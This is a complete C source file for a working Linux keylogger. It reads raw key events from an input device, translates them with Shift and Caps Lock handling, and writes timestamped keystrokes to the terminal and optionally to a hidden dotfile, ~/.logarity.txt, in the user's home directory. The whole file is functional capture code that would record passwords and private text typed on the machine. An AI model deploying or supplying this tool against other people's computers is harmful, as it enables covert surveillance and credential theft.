#include <fcntl.h>
#include <linux/input.h>
#include <stdbool.h>
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

#include <time.h>

#include <string.h>

//-------------------------------------------------------[GLOBAL PROPERTIES]

bool shift_pressed = false;
bool is_logged_to_file = false;
bool is_capson = false;

typedef struct {
    const char *normal;
    const char *shifted;
} KeyEntry;

static const KeyEntry keymap[KEY_MAX + 1] = {
    [KEY_A] = {"a", "A"},
    [KEY_B] = {"b", "B"},
    [KEY_C] = {"c", "C"},
    [KEY_D] = {"d", "D"},
    [KEY_E] = {"e", "E"},
    [KEY_F] = {"f", "F"},
    [KEY_G] = {"g", "G"},
    [KEY_H] = {"h", "H"},
    [KEY_I] = {"i", "I"},
    [KEY_J] = {"j", "J"},
    [KEY_K] = {"k", "K"},
    [KEY_L] = {"l", "L"},
    [KEY_M] = {"m", "M"},
    [KEY_N] = {"n", "N"},
    [KEY_O] = {"o", "O"},
    [KEY_P] = {"p", "P"},
    [KEY_Q] = {"q", "Q"},
    [KEY_R] = {"r", "R"},
    [KEY_S] = {"s", "S"},
    [KEY_T] = {"t", "T"},
    [KEY_U] = {"u", "U"},
    [KEY_V] = {"v", "V"},
    [KEY_W] = {"w", "W"},
    [KEY_X] = {"x", "X"},
    [KEY_Y] = {"y", "Y"},
    [KEY_Z] = {"z", "Z"},

    [KEY_1] = {"1", "!"},
    [KEY_2] = {"2", "@"},
    [KEY_3] = {"3", "#"},
    [KEY_4] = {"4", "$"},
    [KEY_5] = {"5", "%"},
    [KEY_6] = {"6", "^"},
    [KEY_7] = {"7", "&"},
    [KEY_8] = {"8", "*"},
    [KEY_9] = {"9", "("},
    [KEY_0] = {"0", ")"},

    [KEY_MINUS] = {"-", "_"},
    [KEY_EQUAL] = {"=", "+"},
    [KEY_LEFTBRACE] = {"[", "{"},
    [KEY_RIGHTBRACE] = {"]", "}"},
    [KEY_BACKSLASH] = {"\\", "|"},
    [KEY_SEMICOLON] = {";", ":"},
    [KEY_APOSTROPHE] = {"'", "\""},
    [KEY_GRAVE] = {"`", "~"},
    [KEY_COMMA] = {",", "<"},
    [KEY_DOT] = {".", ">"},
    [KEY_SLASH] = {"/", "?"},
    [KEY_SPACE] = {" ", " "},

    [KEY_ENTER] = {"[ENTER]", NULL},
    [KEY_ESC] = {"[ESC]", NULL},
    [KEY_TAB] = {"[TAB]", NULL},
    [KEY_BACKSPACE] = {"[BACKSPACE]", NULL},
    [KEY_LEFTCTRL] = {"[CTRL] + ", NULL},
    [KEY_RIGHTCTRL] = {"[CTRL] + ", NULL},
    [KEY_LEFTALT] = {"[ALT] + ", NULL},
    [KEY_RIGHTALT] = {"[ALT] + ", NULL},
    [KEY_LEFTMETA] = {"[SUPER] + ", NULL},
    [KEY_RIGHTMETA] = {"[SUPER] + ", NULL},
    [KEY_CAPSLOCK] = {"[CAPSLOCK]", NULL},

    [KEY_F1] = {"[F1]", NULL},
    [KEY_F2] = {"[F2]", NULL},
    [KEY_F3] = {"[F3]", NULL},
    [KEY_F4] = {"[F4]", NULL},
    [KEY_F5] = {"[F5]", NULL},
    [KEY_F6] = {"[F6]", NULL},
    [KEY_F7] = {"[F7]", NULL},
    [KEY_F8] = {"[F8]", NULL},
    [KEY_F9] = {"[F9]", NULL},
    [KEY_F10] = {"[F10]", NULL},
    [KEY_F11] = {"[F11]", NULL},
    [KEY_F12] = {"[F12]", NULL},

    [KEY_UP] = {"[UP]", NULL},
    [KEY_DOWN] = {"[DOWN]", NULL},
    [KEY_LEFT] = {"[LEFT]", NULL},
    [KEY_RIGHT] = {"[RIGHT]", NULL},
};

char *return_event_time(struct input_event ev) {
    time_t seconds = ev.time.tv_sec;
    struct tm *time_info = localtime(&seconds);

    char time_buffer[40];
    strftime(time_buffer, sizeof(time_buffer), "%Y-%m-%d %H:%M:%S", time_info);

    int length = snprintf(NULL, 0, "[%s.%02ld]\n", time_buffer, (long)ev.time.tv_usec / 10000);

    char *format_buffer = malloc(length + 1);

    snprintf(format_buffer, length + 1, "[%s.%02ld]", time_buffer, (long)ev.time.tv_usec / 10000);

    return format_buffer;
}

const char *translate_key(int keycode) {
    if (keycode < 0 || keycode > KEY_MAX)
        return NULL;
    const KeyEntry *e = &keymap[keycode];
    bool is_letter = (e->normal && e->shifted && e->normal[0] >= 'a' && e->normal[0] <= 'z' && e->shifted[0] >= 'A' && e->shifted[0] <= 'Z' && e->normal[1] == '\0' && e->shifted[1] == '\0');
    if (is_letter) {
        if ((shift_pressed ^ is_capson) && e->shifted)
            return e->shifted;
        return e->normal;
    }
    if (shift_pressed && e->shifted)
        return e->shifted;
    return e->normal;
}

int main(int argc, char *argv[argc + 1]) {
    if (argc < 2) {
        fprintf(stderr, "Usage: %s /dev/input/eventX\n", argv[0]);
        return EXIT_FAILURE;
    }

    if (argc >= 3 && (strcmp(argv[2], "--log") == 0 || strcmp(argv[2], "-l") == 0))
        is_logged_to_file = true;

    int fd = open(argv[1], O_RDONLY);
    if (fd < 0) {
        perror("open");
        return EXIT_FAILURE;
    }

    struct input_event ev;
    char *user = getenv("HOME");
    puts(user);
    int pathlen = snprintf(NULL, 0, "%s/.logarity.txt", user);
    char path[pathlen + 1];
    snprintf(path, pathlen + 1, "%s/.logarity.txt", user);

    FILE *logfile = fopen(path, "a");
    if (!logfile) {
        perror("fopen failed");
        is_logged_to_file = false;
    }

    while (read(fd, &ev, sizeof(ev)) == sizeof(ev)) {

        if (ev.type != EV_KEY)
            continue;
        if (ev.code == KEY_LEFTSHIFT || ev.code == KEY_RIGHTSHIFT) {
            shift_pressed = (ev.value != 0);
            continue;
        }
        if (ev.code == KEY_CAPSLOCK && ev.value == 1) {
            is_capson = !is_capson;
            continue;
        }

        if (ev.value == 1 || ev.value == 2) { // press or autorepeat
            const char *s = translate_key(ev.code);
            if (s) {
                char *timestamp = return_event_time(ev);
                int length = snprintf(NULL, 0, "%s : %s\n", timestamp, s);
                char output[length + 1];
                snprintf(output, length + 1, "%s : %s\n", timestamp, s);
                free(timestamp);

                if (is_logged_to_file) {
                    fputs(output, logfile);
                    fflush(logfile);
                }
                fputs(output, stdout);
                fflush(stdout);
            }
        }
    }

    if (is_logged_to_file)
        fclose(logfile);
    close(fd);

    return EXIT_SUCCESS;
}
